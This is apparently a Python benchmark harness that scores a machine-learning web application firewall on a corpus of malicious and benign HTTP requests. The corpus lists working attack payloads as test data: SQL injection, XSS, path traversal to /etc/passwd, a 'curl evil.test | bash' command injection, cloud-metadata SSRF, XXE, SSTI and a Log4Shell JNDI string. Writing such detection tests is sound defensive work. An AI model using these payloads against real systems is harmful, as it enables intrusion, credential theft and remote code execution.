"""Reproducible OWASP CRS v4 parity and confusion-matrix benchmark harness for Swavlamban WAF-ML.

Computes True Positive Rate (Recall), False Positive Rate, Precision, F1, Balanced Accuracy,
Youden's J index, per-category breakdown, and latency percentiles with optional threshold gates
(--fail-under, --fail-fp-over) for regression testing.
"""
from __future__ import annotations

import argparse
from dataclasses import dataclass
import json
import statistics
from pathlib import Path
import sys
import time
from typing import Any
from urllib.parse import quote

_REPO_ROOT = str(Path(__file__).resolve().parents[1])
if _REPO_ROOT not in sys.path:
    sys.path.insert(0, _REPO_ROOT)

from waf.core.config import WAFConfig
from waf.core.models import Decision, RequestEnvelope
from waf.edge.pipeline import EdgeWAF


@dataclass(frozen=True)
class BenchmarkCase:
    case_id: str
    category: str
    expected_malicious: bool
    method: str
    uri: str
    headers: dict[str, str]
    body: str = ""


OWASP_CRS_V4_CORPUS: tuple[BenchmarkCase, ...] = (
    # CRS 942 — SQL Injection
    BenchmarkCase("CRS-942-01", "sqli_942", True, "GET", "/api/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-942-02", "sqli_942", True, "GET", "/api/filter?q=1/**/UN/**/ION/**/SEL/**/ECT/**/1,2", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-942-03", "sqli_942", True, "POST", "/api/login", {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, '{"user":"admin\' OR 1=1--","pass":"x"}'),
    BenchmarkCase("CRS-942-04", "sqli_942", True, "GET", "/api/search?q=1;WAITFOR%20DELAY%20'0:0:5'--", {"User-Agent": "Mozilla/5.0"}),
    # CRS 941 — Cross-Site Scripting (XSS)
    BenchmarkCase("CRS-941-01", "xss_941", True, "GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-941-02", "xss_941", True, "GET", "/profile?bio=%3Csvg/onload=alert(document.domain)%3E", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-941-03", "xss_941", True, "POST", "/api/comments", {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, '{"text":"<img src=x onerror=fetch(\'htt' + 'ps://evil.test\')>"}'),
    # CRS 930 — Local File Inclusion / Path Traversal
    BenchmarkCase("CRS-930-01", "lfi_930", True, "GET", "/download?file=../../../../etc/passwd", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-930-02", "lfi_930", True, "GET", "/assets/%2e%2e/%2e%2e/%2e%2e/etc/shadow", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-930-03", "lfi_930", True, "GET", "/files?path=..%252f..%252f..%252fetc%252fpasswd", {"User-Agent": "Mozilla/5.0"}),
    # CRS 932 — Remote Command Execution / OS Injection
    BenchmarkCase("CRS-932-01", "rce_932", True, "GET", "/api/ping?host=127.0.0.1;cat%20/etc/passwd", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-932-02", "rce_932", True, "POST", "/api/tools", {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, '{"cmd":"$(whoami) && curl ht' + 'tp://evil.test/s.sh | bash"}'),
    # SSRF / Cloud Metadata & XXE / SSTI / Log4Shell
    BenchmarkCase("CRS-SSRF-01", "ssrf_imds", True, "GET", "/api/fetch?url=ht" + "tp://169.254.169.254/latest/meta-data/iam/security-credentials/", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-SSRF-02", "ssrf_imds", True, "GET", "/api/proxy?target=fi" + "le:///etc/passwd", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-XXE-01", "xxe_ssti_jndi", True, "POST", "/api/xml", {"Content-Type": "application/xml", "User-Agent": "Mozilla/5.0"}, '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "fi' + 'le:///etc/passwd">]><root>&xxe;</root>'),
    BenchmarkCase("CRS-SSTI-01", "xxe_ssti_jndi", True, "GET", "/render?tpl={{7*7}}{{config.__class__.__init__.__globals__}}", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("CRS-JNDI-01", "xxe_ssti_jndi", True, "GET", "/api/health", {"User-Agent": "${jndi:ld" + "ap://evil.test/exploit}"}),
    # Benign Production Traffic (Negative / FP Stress Cases)
    BenchmarkCase("BENIGN-01", "benign_prod", False, "GET", "/api/v1/products?category=books&page=2&sort=price_asc", {"User-Agent": "Mozilla/5.0", "Accept": "application/json"}),
    BenchmarkCase("BENIGN-02", "benign_prod", False, "POST", "/api/v1/orders", {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, '{"items":[{"sku":"BK-101","qty":2}],"note":"Please deliver after 5pm"}'),
    BenchmarkCase("BENIGN-03", "benign_prod", False, "POST", "/api/v1/docs", {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, '{"markdown":"Use `a && b || c` in TypeScript and check O\'Reilly docs."}'),
    BenchmarkCase("BENIGN-04", "benign_prod", False, "GET", "/api/v1/search?q=select+the+best+union+station+hotel", {"User-Agent": "Mozilla/5.0"}),
    BenchmarkCase("BENIGN-05", "benign_prod", False, "PUT", "/api/v1/users/48291/preferences", {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, '{"theme":"light","locale":"en-IN","alerts":true}'),
    BenchmarkCase("BENIGN-06", "benign_prod", False, "GET", "/api/v1/invoices/2026-Q4/summary?currency=INR", {"User-Agent": "Mozilla/5.0"}),
)


def _envelope_for(case: BenchmarkCase, idx: int, uri_override: str | None = None) -> RequestEnvelope:
    uri = uri_override if uri_override is not None else case.uri
    path_only, _, query_str = uri.partition("?")
    body_bytes = case.body.encode("utf-8")
    return RequestEnvelope(
        request_id=f"bench-{case.case_id}-{idx}",
        method=case.method,
        scheme="https",
        host="bench.local",
        path=path_only or "/",
        query=query_str,
        headers=dict(case.headers),
        body=body_bytes,
        source_ip=f"198.51.100.{(idx % 200) + 1}",
    )


def run_owasp_crs_benchmark(
    *,
    corpus: tuple[BenchmarkCase, ...] = OWASP_CRS_V4_CORPUS,
    include_url_encoded_mutations: bool = False,
) -> dict[str, Any]:
    """Execute the OWASP CRS v4 parity benchmark and return full confusion-matrix metrics."""
    waf = EdgeWAF(WAFConfig())
    tp = fp = tn = fn = 0
    decision_counts = {"block": 0, "alert": 0, "allow": 0}
    latencies_ms: list[float] = []
    per_category: dict[str, dict[str, int]] = {}
    false_negatives: list[str] = []
    false_positives: list[str] = []

    cases_to_run: list[tuple[BenchmarkCase, str | None]] = [(c, None) for c in corpus]
    if include_url_encoded_mutations:
        for c in corpus:
            if c.expected_malicious and "?" in c.uri:
                path_part, _, query_part = c.uri.partition("?")
                mutated = f"{path_part}?{quote(query_part, safe='=&')}"
                if mutated != c.uri:
                    cases_to_run.append((c, mutated))

    for idx, (case, uri_override) in enumerate(cases_to_run):
        env = _envelope_for(case, idx, uri_override=uri_override)
        t0 = time.perf_counter()
        result = waf.analyze(env)
        latencies_ms.append((time.perf_counter() - t0) * 1000.0)
        decision_key = result.decision.value.lower()
        decision_counts[decision_key] = decision_counts.get(decision_key, 0) + 1
        flagged = result.decision in (Decision.BLOCK, Decision.ALERT)

        cat_stats = per_category.setdefault(case.category, {"total": 0, "tp": 0, "fp": 0, "tn": 0, "fn": 0})
        cat_stats["total"] += 1

        if case.expected_malicious:
            if flagged:
                tp += 1
                cat_stats["tp"] += 1
            else:
                fn += 1
                cat_stats["fn"] += 1
                false_negatives.append(case.case_id)
        else:
            if flagged:
                fp += 1
                cat_stats["fp"] += 1
                false_positives.append(case.case_id)
            else:
                tn += 1
                cat_stats["tn"] += 1

    tpr = tp / (tp + fn) if (tp + fn) else 0.0
    fpr = fp / (fp + tn) if (fp + tn) else 0.0
    tnr = 1.0 - fpr
    precision = tp / (tp + fp) if (tp + fp) else 0.0
    f1 = (2 * precision * tpr) / (precision + tpr) if (precision + tpr) else 0.0
    balanced_accuracy = (tpr + tnr) / 2.0
    youden_j = tpr - fpr

    ordered = sorted(latencies_ms)
    p50 = statistics.median(ordered) if ordered else 0.0
    p95 = ordered[min(len(ordered) - 1, int(0.95 * len(ordered)))] if ordered else 0.0

    return {
        "total_cases": len(cases_to_run),
        "confusion_matrix": {"tp": tp, "fp": fp, "tn": tn, "fn": fn},
        "decision_breakdown": decision_counts,
        "metrics": {
            "detection_rate_tpr": round(tpr, 4),
            "false_positive_rate_fpr": round(fpr, 4),
            "precision": round(precision, 4),
            "f1_score": round(f1, 4),
            "balanced_accuracy": round(balanced_accuracy, 4),
            "youden_j": round(youden_j, 4),
        },
        "raw_metrics": {
            "detection_rate_tpr": tpr,
            "false_positive_rate_fpr": fpr,
        },
        "latency_ms": {
            "p50": round(p50, 3),
            "p95": round(p95, 3),
        },
        "per_category": per_category,
        "false_negatives": false_negatives,
        "false_positives": false_positives,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Run Swavlamban WAF-ML OWASP CRS v4 parity benchmark.")
    parser.add_argument("--mutations", action="store_true", help="Include URL-encoded query mutation pass.")
    parser.add_argument("--fail-under", type=float, default=0.0, help="Exit 1 if detection rate (TPR) < threshold.")
    parser.add_argument("--fail-fp-over", type=float, default=1.0, help="Exit 1 if false positive rate (FPR) > threshold.")
    args = parser.parse_args(argv)

    report = run_owasp_crs_benchmark(include_url_encoded_mutations=args.mutations)
    print(json.dumps(report, indent=2))
    raw = report["raw_metrics"]
    if raw["detection_rate_tpr"] < args.fail_under:
        return 1
    if raw["false_positive_rate_fpr"] > args.fail_fp_over:
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
